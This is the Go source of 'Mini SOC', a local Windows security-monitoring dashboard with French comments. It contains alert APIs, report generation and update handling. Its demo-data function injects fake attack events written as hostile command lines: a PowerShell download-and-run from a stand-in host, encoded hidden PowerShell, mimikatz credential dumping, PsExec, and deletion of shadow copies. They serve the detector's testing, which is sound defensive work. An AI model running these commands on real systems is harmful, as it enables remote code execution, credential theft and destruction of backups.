package main

import (
	"crypto/rand"
	_ "embed"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"html/template"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"
)

//go:embed web/index.html
var indexHTML string

var appVersion = "1.5.0"

const basePort = 8765

var token string

func main() {
	noElevate := flag.Bool("no-elevate", false, "ne pas demander les droits administrateur")
	noBrowser := flag.Bool("no-browser", false, "ne pas ouvrir le navigateur")
	demo := flag.Bool("demo", false, "injecter des alertes de démonstration au démarrage")
	afterUpdate := flag.Bool("after-update", false, "lancé par la mise à jour automatique")
	dir := flag.String("data", "", "dossier des données")
	flag.Parse()

	// Déjà lancé ? On ouvre simplement le tableau de bord.
	if *afterUpdate {
		go cleanupOldExe()
	} else if url := runningInstance(); url != "" {
		openBrowser(url)
		return
	}

	admin := isAdmin()
	if !admin && !*noElevate {
		if relaunchElevated() {
			// Le navigateur est ouvert par ce processus (non administrateur) une fois le tableau de bord prêt.
			for i := 0; i < 60; i++ {
				time.Sleep(500 * time.Millisecond)
				if url := runningInstance(); url != "" {
					if !*noBrowser {
						openBrowser(url)
					}
					return
				}
			}
			return
		}
	}

	dataDir := *dir
	if dataDir == "" {
		base, err := os.UserCacheDir()
		if err != nil {
			base = "."
		}
		dataDir = filepath.Join(base, "MiniSOC")
	}
	_ = os.MkdirAll(dataDir, 0700)
	if lf, err := os.OpenFile(filepath.Join(dataDir, "minisoc.log"), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600); err == nil {
		log.SetOutput(io.MultiWriter(lf, os.Stderr))
	}
	log.Printf("Mini SOC %s démarré (admin=%v, données=%s)", appVersion, admin, dataDir)

	b := make([]byte, 16)
	_, _ = rand.Read(b)
	token = hex.EncodeToString(b)

	a := newApp(dataDir)
	a.admin = admin
	if *demo {
		a.mu.Lock()
		a.injectDemo()
		a.mu.Unlock()
	}

	var ln net.Listener
	var port int
	var err error
	if *afterUpdate {
		// Après une mise à jour : on attend que l'ancienne version libère son port
		// pour que le tableau de bord déjà ouvert reste à la même adresse.
		for i := 0; i < 40 && ln == nil; i++ {
			if ln, err = net.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", basePort)); err != nil {
				ln = nil
				time.Sleep(250 * time.Millisecond)
			}
		}
		port = basePort
	}
	for p := basePort; ln == nil && p < basePort+20; p++ {
		if ln, err = net.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", p)); err == nil {
			port = p
		} else {
			ln = nil
		}
	}
	if ln == nil {
		fatal("Impossible d'ouvrir un port local pour le tableau de bord : " + err.Error())
	}
	url := fmt.Sprintf("http://127.0.0.1:%d/", port)
	go a.loop()
	go a.updateLoop()
	if d := a.p.Settings.WSLDistro; d != "" {
		keeper.set(d)
	}
	if !*noBrowser {
		go func() { time.Sleep(600 * time.Millisecond); openBrowser(url) }()
	}
	log.Printf("Tableau de bord : %s", url)
	srv := &http.Server{Handler: a.routes(port), ReadHeaderTimeout: 10 * time.Second}
	if err := srv.Serve(ln); err != nil {
		fatal(err.Error())
	}
}

func runningInstance() string {
	cl := &http.Client{Timeout: 700 * time.Millisecond}
	for port := basePort; port < basePort+20; port++ {
		url := fmt.Sprintf("http://127.0.0.1:%d/", port)
		resp, err := cl.Get(url + "api/ping")
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 100))
		resp.Body.Close()
		if strings.Contains(string(body), "minisoc") {
			return url
		}
	}
	return ""
}

func (a *App) routes(port int) http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("/", a.hIndex)
	mux.HandleFunc("/api/ping", func(w http.ResponseWriter, r *http.Request) { io.WriteString(w, `{"app":"minisoc"}`) })
	mux.HandleFunc("/api/summary", a.hSummary)
	mux.HandleFunc("/api/alerts", a.hAlerts)
	mux.HandleFunc("/api/alert", a.hAlert)
	mux.HandleFunc("/api/events", a.hEvents)
	mux.HandleFunc("/api/network", a.hNetwork)
	mux.HandleFunc("/api/rules", a.hRules)
	mux.HandleFunc("/api/action", a.hAction)
	mux.HandleFunc("/rapport", a.hReport)
	mux.HandleFunc("/api/update", a.hUpdate)
	mux.HandleFunc("/api/autostart", a.hAutostart)
	allowed := map[string]bool{fmt.Sprintf("127.0.0.1:%d", port): true, fmt.Sprintf("localhost:%d", port): true}
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// Protection contre le DNS rebinding et les requêtes d'autres sites.
		if !allowed[r.Host] {
			http.Error(w, "hôte refusé", http.StatusForbidden)
			return
		}
		if r.Method == http.MethodPost && r.Header.Get("X-SOC-Token") != token {
			http.Error(w, "jeton invalide", http.StatusForbidden)
			return
		}
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("X-Frame-Options", "DENY")
		w.Header().Set("Cache-Control", "no-store")
		mux.ServeHTTP(w, r)
	})
}

func writeJSON(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	_ = json.NewEncoder(w).Encode(v)
}

func (a *App) hIndex(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Content-Security-Policy", "default-src 'self'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src 'self' data:; connect-src 'self'")
	io.WriteString(w, strings.Replace(indexHTML, "{{TOKEN}}", token, 1))
}

func (a *App) hSummary(w http.ResponseWriter, r *http.Request) {
	a.mu.Lock()
	defer a.mu.Unlock()
	now := time.Now()
	open := map[string]int{"critique": 0, "elevee": 0, "moyenne": 0, "faible": 0}
	status := map[string]int{"nouvelle": 0, "en_cours": 0, "resolue": 0, "faux_positif": 0}
	hours := make([]map[string]int, 24)
	for i := range hours {
		hours[i] = map[string]int{}
	}
	techniques := map[string]int{}
	techName := map[string]string{}
	lastID := 0
	for _, al := range a.p.Alerts {
		status[al.Status]++
		if al.Status == "nouvelle" || al.Status == "en_cours" {
			open[al.Severity]++
		}
		h := int(now.Sub(al.LastSeen).Hours())
		if h >= 0 && h < 24 {
			hours[23-h][al.Severity]++
		}
		if al.Mitre != "" {
			techniques[al.Mitre]++
			techName[al.Mitre] = al.MitreName
		}
		if al.ID > lastID {
			lastID = al.ID
		}
	}
	type tc struct {
		ID    string `json:"id"`
		Name  string `json:"name"`
		URL   string `json:"url"`
		Count int    `json:"count"`
	}
	tops := []tc{}
	for k, v := range techniques {
		tops = append(tops, tc{k, techName[k], mitreURL(k), v})
	}
	sort.Slice(tops, func(i, j int) bool {
		if tops[i].Count != tops[j].Count {
			return tops[i].Count > tops[j].Count
		}
		return tops[i].ID < tops[j].ID
	})
	if len(tops) > 6 {
		tops = tops[:6]
	}
	var chs []*ChannelState
	for _, c := range channels {
		chs = append(chs, a.chans[c.Name])
	}
	hostname, _ := os.Hostname()
	recent := []*Alert{}
	for i := len(a.p.Alerts) - 1; i >= 0 && len(recent) < 6; i-- {
		recent = append(recent, a.p.Alerts[i])
	}
	suspicious := 0
	established := 0
	for _, c := range a.conns {
		if c.Suspicious {
			suspicious++
		}
		if !c.Listening && c.RemotePort != 0 {
			established++
		}
	}
	writeJSON(w, map[string]any{
		"version": appVersion, "host": hostname, "admin": a.admin, "now": now, "started": a.started,
		"lastScan": a.lastScan, "open": open, "status": status, "hours": hours, "techniques": tops,
		"channels": chs, "sys": a.sys, "eventsTotal": a.p.EventsTotal, "alertsTotal": len(a.p.Alerts),
		"lastAlertId": lastID, "recent": recent, "netErr": a.netErr, "connSuspicious": suspicious,
		"connEstablished": established, "interval": a.p.Settings.ScanIntervalSec,
		"update": map[string]any{"available": a.upd.Available, "latest": a.upd.Latest, "busy": a.upd.Busy},
		"wsl":    keeper.status(),
		"fwlog":  map[string]any{"path": a.fw.path, "lines": a.fw.lines, "last": a.fw.last, "err": a.fw.err},
	})
}

func (a *App) hAlerts(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	st, sev, search := q.Get("status"), q.Get("severity"), strings.ToLower(q.Get("q"))
	a.mu.Lock()
	defer a.mu.Unlock()
	out := []*Alert{}
	for i := len(a.p.Alerts) - 1; i >= 0; i-- {
		al := a.p.Alerts[i]
		if st == "ouvertes" && al.Status != "nouvelle" && al.Status != "en_cours" {
			continue
		}
		if st != "" && st != "ouvertes" && st != "toutes" && al.Status != st {
			continue
		}
		if sev != "" && al.Severity != sev {
			continue
		}
		if search != "" {
			hay := strings.ToLower(al.Title + " " + al.RuleID + " " + al.Mitre)
			for k, v := range al.Details {
				hay += " " + strings.ToLower(k+" "+v)
			}
			if !strings.Contains(hay, search) {
				continue
			}
		}
		out = append(out, al)
		if len(out) >= 1000 {
			break
		}
	}
	writeJSON(w, out)
}

func (a *App) findAlert(id int) *Alert {
	for _, al := range a.p.Alerts {
		if al.ID == id {
			return al
		}
	}
	return nil
}

var statusLabel = map[string]string{"nouvelle": "Nouvelle", "en_cours": "En cours", "resolue": "Résolue", "faux_positif": "Faux positif"}

func (a *App) hAlert(w http.ResponseWriter, r *http.Request) {
	id, _ := strconv.Atoi(r.URL.Query().Get("id"))
	a.mu.Lock()
	defer a.mu.Unlock()
	al := a.findAlert(id)
	if al == nil {
		http.Error(w, "alerte introuvable", http.StatusNotFound)
		return
	}
	if r.Method == http.MethodPost {
		var req struct {
			Status string `json:"status"`
			Note   string `json:"note"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<16)).Decode(&req); err != nil {
			http.Error(w, "requête invalide", http.StatusBadRequest)
			return
		}
		if req.Status != "" && statusLabel[req.Status] != "" && req.Status != al.Status {
			al.History = append(al.History, Note{time.Now(), fmt.Sprintf("Statut : %s → %s", statusLabel[al.Status], statusLabel[req.Status])})
			al.Status = req.Status
		}
		if n := strings.TrimSpace(req.Note); n != "" {
			al.Notes = append(al.Notes, Note{time.Now(), truncate(n, 4000)})
		}
		a.dirty = true
		a.save()
	}
	evs := []*Event{}
	keys := map[string]bool{}
	for _, k := range al.EventKeys {
		keys[k] = true
	}
	for i := len(a.p.Events) - 1; i >= 0 && len(evs) < 20; i-- {
		if keys[a.p.Events[i].Key] {
			evs = append(evs, a.p.Events[i])
		}
	}
	writeJSON(w, map[string]any{"alert": al, "events": evs})
}

func (a *App) hEvents(w http.ResponseWriter, r *http.Request) {
	q := strings.ToLower(r.URL.Query().Get("q"))
	only := r.URL.Query().Get("alerted") == "1"
	a.mu.Lock()
	defer a.mu.Unlock()
	out := []*Event{}
	for i := len(a.p.Events) - 1; i >= 0 && len(out) < 500; i-- {
		e := a.p.Events[i]
		if only && !e.Alerted {
			continue
		}
		if q != "" {
			hay := strings.ToLower(e.Summary + " " + e.Channel + " " + strconv.Itoa(e.EventID))
			if !strings.Contains(hay, q) {
				continue
			}
		}
		out = append(out, e)
	}
	writeJSON(w, out)
}

func (a *App) hNetwork(w http.ResponseWriter, r *http.Request) {
	a.mu.Lock()
	defer a.mu.Unlock()
	conns := append([]Conn(nil), a.conns...)
	sort.SliceStable(conns, func(i, j int) bool {
		if conns[i].Suspicious != conns[j].Suspicious {
			return conns[i].Suspicious
		}
		if conns[i].Listening != conns[j].Listening {
			return !conns[i].Listening
		}
		return conns[i].Process < conns[j].Process
	})
	writeJSON(w, map[string]any{"conns": conns, "err": a.netErr, "ports": a.p.Settings.SuspiciousPorts})
}

func (a *App) hRules(w http.ResponseWriter, r *http.Request) {
	a.mu.Lock()
	defer a.mu.Unlock()
	if r.Method == http.MethodPost {
		var req struct {
			Toggle     string    `json:"toggle"`
			Enabled    bool      `json:"enabled"`
			Settings   *Settings `json:"settings"`
			Suppress   int       `json:"suppress"`
			Unsuppress *int      `json:"unsuppress"`
			Repo       *string   `json:"repo"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<16)).Decode(&req); err != nil {
			http.Error(w, "requête invalide", http.StatusBadRequest)
			return
		}
		if req.Toggle != "" && ruleByID[req.Toggle] != nil {
			a.p.RuleEnabled[req.Toggle] = req.Enabled
		}
		if req.Suppress > 0 {
			if al := a.findAlert(req.Suppress); al != nil {
				exists := false
				for _, sp := range a.p.Suppress {
					if sp.RuleID == al.RuleID && sp.Key == al.DedupKey {
						exists = true
					}
				}
				key := al.DedupKey
				if al.RuleID == "NET-02" && al.Details["Port"] != "" {
					key = "TCP/" + al.Details["Port"] // format de clé v1.1
				}
				for _, sp := range a.p.Suppress {
					if sp.RuleID == al.RuleID && sp.Key == key {
						exists = true
					}
				}
				if !exists {
					a.p.Suppress = append(a.p.Suppress, Suppression{RuleID: al.RuleID, Key: key, Label: alertLabel(al), Created: time.Now()})
				}
				if al.Status == "nouvelle" || al.Status == "en_cours" {
					al.History = append(al.History, Note{time.Now(), "Statut : " + statusLabel[al.Status] + " → Faux positif (ignorée à l'avenir)"})
					al.Status = "faux_positif"
				}
			}
		}
		if req.Repo != nil {
			r := strings.TrimSpace(*req.Repo)
			r = strings.TrimSuffix(strings.TrimPrefix(strings.TrimPrefix(r, "https://github.com/"), "github.com/"), "/")
			r = strings.TrimSuffix(r, ".git")
			if r != "" && !reRepo.MatchString(r) {
				http.Error(w, "Dépôt invalide : écris-le sous la forme utilisateur/depot", http.StatusBadRequest)
				return
			}
			if r != a.p.Settings.UpdateRepo {
				a.p.Settings.UpdateRepo = r
				a.upd = UpdateInfo{Repo: r}
			}
		}
		if u := req.Unsuppress; u != nil && *u >= 0 && *u < len(a.p.Suppress) {
			a.p.Suppress = append(a.p.Suppress[:*u], a.p.Suppress[*u+1:]...)
		}
		if s := req.Settings; s != nil {
			if s.BruteThreshold >= 2 && s.BruteThreshold <= 1000 {
				a.p.Settings.BruteThreshold = s.BruteThreshold
			}
			if s.BruteWindowMin >= 1 && s.BruteWindowMin <= 1440 {
				a.p.Settings.BruteWindowMin = s.BruteWindowMin
			}
			if s.ScanIntervalSec >= 5 && s.ScanIntervalSec <= 3600 {
				a.p.Settings.ScanIntervalSec = s.ScanIntervalSec
			}
			if s.ScanPorts >= 3 && s.ScanPorts <= 1000 {
				a.p.Settings.ScanPorts = s.ScanPorts
			}
			if s.ScanWindowSec >= 5 && s.ScanWindowSec <= 3600 {
				a.p.Settings.ScanWindowSec = s.ScanWindowSec
			}
			if s.SuspiciousPorts != nil {
				var ports []int
				for _, p := range s.SuspiciousPorts {
					if p > 0 && p < 65536 {
						ports = append(ports, p)
					}
				}
				a.p.Settings.SuspiciousPorts = ports
			}
		}
		a.dirty = true
		a.save()
	}
	out := make([]RuleInfo, len(ruleList))
	copy(out, ruleList)
	for i := range out {
		out[i].Enabled = a.ruleEnabled(out[i].ID)
	}
	sup := a.p.Suppress
	if sup == nil {
		sup = []Suppression{}
	}
	writeJSON(w, map[string]any{"rules": out, "settings": a.p.Settings, "suppressions": sup})
}

func (a *App) hAction(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "POST requis", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		Action string `json:"action"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<12)).Decode(&req); err != nil {
		http.Error(w, "requête invalide", http.StatusBadRequest)
		return
	}
	switch req.Action {
	case "scan":
		select {
		case a.scanReq <- struct{}{}:
		default:
		}
		writeJSON(w, map[string]any{"message": "Analyse lancée."})
	case "demo":
		a.mu.Lock()
		n := a.injectDemo()
		a.save()
		a.mu.Unlock()
		writeJSON(w, map[string]any{"message": fmt.Sprintf("%d événements de démonstration injectés et analysés par le moteur.", n)})
	case "clear-tests":
		a.mu.Lock()
		var keep []*Alert
		for _, al := range a.p.Alerts {
			if !al.Test {
				keep = append(keep, al)
			}
		}
		var keepE []*Event
		for _, e := range a.p.Events {
			if !e.Test {
				keepE = append(keepE, e)
			}
		}
		removed := len(a.p.Alerts) - len(keep)
		a.p.Alerts, a.p.Events = keep, keepE
		for k := range a.failures {
			if strings.Contains(k, "10.10.10.66") || strings.Contains(k, "demo") {
				delete(a.failures, k)
			}
		}
		delete(a.bruteIPs, "10.10.10.66")
		a.dirty = true
		a.save()
		a.mu.Unlock()
		writeJSON(w, map[string]any{"message": fmt.Sprintf("%d alertes de démonstration supprimées.", removed)})
	case "audit":
		if !isAdmin() {
			writeJSON(w, map[string]any{"message": "Droits administrateur nécessaires : relance Mini SOC en administrateur.", "results": []CmdResult{}})
			return
		}
		res := enableAudit()
		writeJSON(w, map[string]any{"message": "Configuration de l'audit terminée.", "results": res})
	case "firewall-log":
		if !isAdmin() {
			writeJSON(w, map[string]any{"message": "Droits administrateur nécessaires : relance Mini SOC en administrateur."})
			return
		}
		res := enableFirewallLog()
		select {
		case a.scanReq <- struct{}{}:
		default:
		}
		msg := "Journalisation activée : les paquets bloqués par le pare-feu sont maintenant analysés (détection de scans)."
		if !res.OK {
			msg = "Échec : " + res.Output
		}
		writeJSON(w, map[string]any{"message": msg, "results": []CmdResult{res}})
	case "reset":
		a.mu.Lock()
		a.p.Alerts, a.p.Events = nil, nil
		a.p.NextID = 1
		a.dirty = true
		a.save()
		a.mu.Unlock()
		writeJSON(w, map[string]any{"message": "Alertes et événements effacés."})
	case "quit":
		a.mu.Lock()
		a.dirty = true
		a.save()
		a.mu.Unlock()
		writeJSON(w, map[string]any{"message": "Mini SOC arrêté."})
		go func() { time.Sleep(300 * time.Millisecond); os.Exit(0) }()
	default:
		http.Error(w, "action inconnue", http.StatusBadRequest)
	}
}

type CmdResult struct {
	Label  string `json:"label"`
	OK     bool   `json:"ok"`
	Output string `json:"output"`
}

// injectDemo crée de faux événements réalistes et les fait passer dans le vrai moteur (verrou tenu).
func (a *App) injectDemo() int {
	now := time.Now()
	n := 0
	mk := func(off time.Duration, ch string, id int, data map[string]string) {
		n++
		e := &Event{Key: fmt.Sprintf("DEMO#%d-%d", now.UnixNano(), n), Channel: ch, EventID: id, Time: now.Add(off), Computer: "DEMO", Data: data, Test: true}
		e.Summary = summarize(e)
		e.Alerted = a.processEvent(e)
		a.addEvent(e)
		a.p.EventsTotal++
	}
	for i := 0; i < 7; i++ {
		mk(-22*time.Minute+time.Duration(i)*15*time.Second, "Security", 4625, map[string]string{"TargetUserName": "admin", "TargetDomainName": "DEMO", "IpAddress": "10.10.10.66", "LogonType": "3", "Status": "0xc000006d", "SubStatus": "0xc000006a", "WorkstationName": "KALI"})
	}
	mk(-18*time.Minute, "Security", 4624, map[string]string{"TargetUserName": "admin", "TargetDomainName": "DEMO", "IpAddress": "10.10.10.66", "LogonType": "3", "WorkstationName": "KALI"})
	mk(-16*time.Minute, "Security", 4688, map[string]string{"NewProcessName": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all", "SubjectUserName": "admin", "SubjectDomainName": "DEMO", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"})
	mk(-15*time.Minute, "Security", 4720, map[string]string{"TargetUserName": "support_it", "TargetDomainName": "DEMO", "SubjectUserName": "admin", "SubjectDomainName": "DEMO", "TargetSid": "S-1-5-21-1000-1000-1000-1010"})
	mk(-15*time.Minute+20*time.Second, "Security", 4732, map[string]string{"MemberName": "-", "MemberSid": "S-1-5-21-1000-1000-1000-1010", "TargetUserName": "Administrateurs", "TargetSid": "S-1-5-32-544", "SubjectUserName": "admin", "SubjectDomainName": "DEMO"})
	mk(-12*time.Minute, "Microsoft-Windows-PowerShell/Operational", 4104, map[string]string{"ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.66/payload.ps1')", "Path": ""})
	mk(-11*time.Minute, "Security", 4688, map[string]string{"NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", "SubjectUserName": "admin", "SubjectDomainName": "DEMO", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"})
	mk(-9*time.Minute, "System", 7045, map[string]string{"ServiceName": "WinUpdateHelper", "ImagePath": "C:\\Users\\Public\\svchost.exe", "StartType": "auto start", "AccountName": "LocalSystem"})
	mk(-7*time.Minute, "Security", 4688, map[string]string{"NewProcessName": "C:\\Users\\Public\\mimikatz.exe", "CommandLine": "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit", "SubjectUserName": "admin", "SubjectDomainName": "DEMO", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"})
	mk(-6*time.Minute, "Security", 4688, map[string]string{"NewProcessName": "C:\\Users\\Public\\PsExec64.exe", "CommandLine": "PsExec64.exe \\\\10.10.10.20 -s -accepteula cmd.exe", "SubjectUserName": "admin", "SubjectDomainName": "DEMO", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"})
	mk(-5*time.Minute, "Security", 4688, map[string]string{"NewProcessName": "C:\\Windows\\System32\\vssadmin.exe", "CommandLine": "vssadmin.exe delete shadows /all /quiet", "SubjectUserName": "admin", "SubjectDomainName": "DEMO", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"})
	mk(-4*time.Minute, "Microsoft-Windows-Sysmon/Operational", 3, map[string]string{"Image": "C:\\Users\\Public\\svchost.exe", "DestinationIp": "10.10.10.66", "DestinationPort": "4444", "User": "DEMO\\admin", "Protocol": "tcp"})
	mk(-2*time.Minute, "Security", 1102, map[string]string{"SubjectUserName": "admin", "SubjectDomainName": "DEMO"})
	return n
}

// ---------- Rapport ----------

var reportTpl = template.Must(template.New("r").Funcs(template.FuncMap{
	"dt": func(t time.Time) string { return t.Local().Format("02/01/2006 15:04") },
	"sev": func(s string) string {
		return map[string]string{"critique": "Critique", "elevee": "Élevée", "moyenne": "Moyenne", "faible": "Faible"}[s]
	},
	"st": func(s string) string { return statusLabel[s] },
}).Parse(`<!DOCTYPE html><html lang="fr"><head><meta charset="utf-8"><title>Rapport Mini SOC – {{.Host}}</title>
<style>body{font-family:Segoe UI,Arial,sans-serif;color:#1b2430;margin:32px;font-size:13px}h1{font-size:22px;margin:0}h2{font-size:16px;margin-top:28px;border-bottom:2px solid #1b2430;padding-bottom:4px}
.meta{color:#5b6777;margin:4px 0 20px}.kpis{display:flex;gap:12px}.k{border:1px solid #d4dae3;border-radius:8px;padding:10px 16px;min-width:110px}.k b{display:block;font-size:22px}
table{border-collapse:collapse;width:100%;margin-top:8px}th,td{border-bottom:1px solid #e3e7ee;padding:6px 8px;text-align:left;vertical-align:top}th{background:#f3f5f8}
.s{font-weight:600;border-radius:4px;padding:1px 6px;font-size:11px;color:#fff}.critique{background:#c62828}.elevee{background:#e8590c}.moyenne{background:#c99700}.faible{background:#2f7ed8}
.small{color:#5b6777;font-size:11px}@media print{button{display:none}}</style></head><body>
<button onclick="window.print()" style="float:right;padding:8px 14px">Imprimer / PDF</button>
<h1>Rapport d'activité – Mini SOC</h1><div class="meta">Machine : <b>{{.Host}}</b> · Généré le {{dt .Now}} · Période : depuis le {{dt .Since}}</div>
<div class="kpis"><div class="k"><b>{{.Total}}</b>alertes</div><div class="k"><b>{{.Open}}</b>ouvertes</div><div class="k"><b>{{index .BySev "critique"}}</b>critiques</div><div class="k"><b>{{index .BySev "elevee"}}</b>élevées</div><div class="k"><b>{{.Events}}</b>événements analysés</div></div>
<h2>Techniques MITRE ATT&CK observées</h2><table><tr><th>Technique</th><th>Nom</th><th>Alertes</th></tr>{{range .Tech}}<tr><td>{{.ID}}</td><td>{{.Name}}</td><td>{{.Count}}</td></tr>{{else}}<tr><td colspan="3">Aucune</td></tr>{{end}}</table>
<h2>Alertes</h2><table><tr><th>#</th><th>Gravité</th><th>Alerte</th><th>MITRE</th><th>Détails</th><th>Nb</th><th>Dernière vue</th><th>Statut</th></tr>
{{range .Alerts}}<tr><td>{{.ID}}</td><td><span class="s {{.Severity}}">{{sev .Severity}}</span></td><td>{{.Title}}{{if .Test}} <span class="small">(démo)</span>{{end}}</td><td>{{.Mitre}}</td><td class="small">{{range $k,$v := .Details}}<div><b>{{$k}}</b> : {{$v}}</div>{{end}}</td><td>{{.Count}}</td><td>{{dt .LastSeen}}</td><td>{{st .Status}}{{range .Notes}}<div class="small">📝 {{.Text}}</div>{{end}}</td></tr>{{else}}<tr><td colspan="8">Aucune alerte.</td></tr>{{end}}</table>
<p class="small">Rapport généré par Mini SOC {{.Version}}.</p></body></html>`))

func (a *App) hReport(w http.ResponseWriter, r *http.Request) {
	a.mu.Lock()
	defer a.mu.Unlock()
	host, _ := os.Hostname()
	bySev := map[string]int{"critique": 0, "elevee": 0, "moyenne": 0, "faible": 0}
	open := 0
	tech := map[string]int{}
	names := map[string]string{}
	alerts := make([]*Alert, 0, len(a.p.Alerts))
	for i := len(a.p.Alerts) - 1; i >= 0; i-- {
		al := a.p.Alerts[i]
		alerts = append(alerts, al)
		bySev[al.Severity]++
		if al.Status == "nouvelle" || al.Status == "en_cours" {
			open++
		}
		if al.Mitre != "" {
			tech[al.Mitre]++
			names[al.Mitre] = al.MitreName
		}
	}
	sort.SliceStable(alerts, func(i, j int) bool { return sevRank[alerts[i].Severity] > sevRank[alerts[j].Severity] })
	type t struct {
		ID, Name string
		Count    int
	}
	var ts []t
	for k, v := range tech {
		ts = append(ts, t{k, names[k], v})
	}
	sort.Slice(ts, func(i, j int) bool { return ts[i].Count > ts[j].Count })
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	_ = reportTpl.Execute(w, map[string]any{"Host": host, "Now": time.Now(), "Since": a.p.FirstRun, "Total": len(alerts), "Open": open,
		"BySev": bySev, "Events": a.p.EventsTotal, "Tech": ts, "Alerts": alerts, "Version": appVersion})
}

// alertLabel décrit en une ligne l'activité ignorée (ex. « Nouveau port en écoute · Port : 7070 »).
func alertLabel(al *Alert) string {
	for _, k := range []string{"Port", "Destination", "Source", "Service", "Tâche", "Nouveau compte", "Membre ajouté", "Outil", "Menace", "Indicateur", "Commande", "Compte", "Profil", "Processus"} {
		if v := al.Details[k]; v != "" {
			return al.Title + " · " + k + " : " + truncate(v, 120)
		}
	}
	return al.Title + " · " + truncate(al.DedupKey, 120)
}

// ---------- Mises à jour ----------

func (a *App) runCheck() {
	a.mu.Lock()
	repo := a.p.Settings.UpdateRepo
	a.mu.Unlock()
	info, err := checkUpdate(repo)
	if err != nil {
		info.Err = err.Error()
	}
	a.mu.Lock()
	if !a.upd.Busy && a.p.Settings.UpdateRepo == repo {
		a.upd = info
	}
	a.mu.Unlock()
}

func (a *App) updateLoop() {
	time.Sleep(time.Minute)
	for {
		a.mu.Lock()
		due := a.p.Settings.UpdateRepo != "" && time.Since(a.upd.Checked) > 24*time.Hour
		a.mu.Unlock()
		if due {
			a.runCheck()
		}
		time.Sleep(30 * time.Minute)
	}
}

func (a *App) hUpdate(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodPost {
		var req struct {
			Action string `json:"action"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<12)).Decode(&req); err != nil {
			http.Error(w, "requête invalide", http.StatusBadRequest)
			return
		}
		switch req.Action {
		case "check":
			a.runCheck()
		case "install":
			a.mu.Lock()
			info := a.upd
			if !info.Available || info.Busy {
				a.mu.Unlock()
				http.Error(w, "aucune mise à jour à installer", http.StatusConflict)
				return
			}
			a.upd.Busy, a.upd.Err = true, ""
			a.mu.Unlock()
			go func() {
				setStatus := func(s string) { a.mu.Lock(); a.upd.Status = s; a.mu.Unlock() }
				var err error
				if selfPath == "" {
					err = errors.New("chemin du programme introuvable")
				} else {
					err = installUpdate(info, selfPath, setStatus)
				}
				if err != nil {
					log.Printf("mise à jour échouée : %v", err)
					a.mu.Lock()
					a.upd.Busy, a.upd.Err, a.upd.Status = false, err.Error(), ""
					a.mu.Unlock()
					return
				}
				a.mu.Lock()
				a.dirty = true
				a.save()
				a.mu.Unlock()
				restartSelf()
				a.mu.Lock()
				a.upd.Busy, a.upd.Err = false, "Nouvelle version installée, mais le redémarrage automatique a échoué : relance MiniSOC.exe."
				a.mu.Unlock()
			}()
		default:
			http.Error(w, "action inconnue", http.StatusBadRequest)
			return
		}
	}
	a.mu.Lock()
	defer a.mu.Unlock()
	writeJSON(w, map[string]any{"version": appVersion, "info": a.upd, "repo": a.p.Settings.UpdateRepo})
}
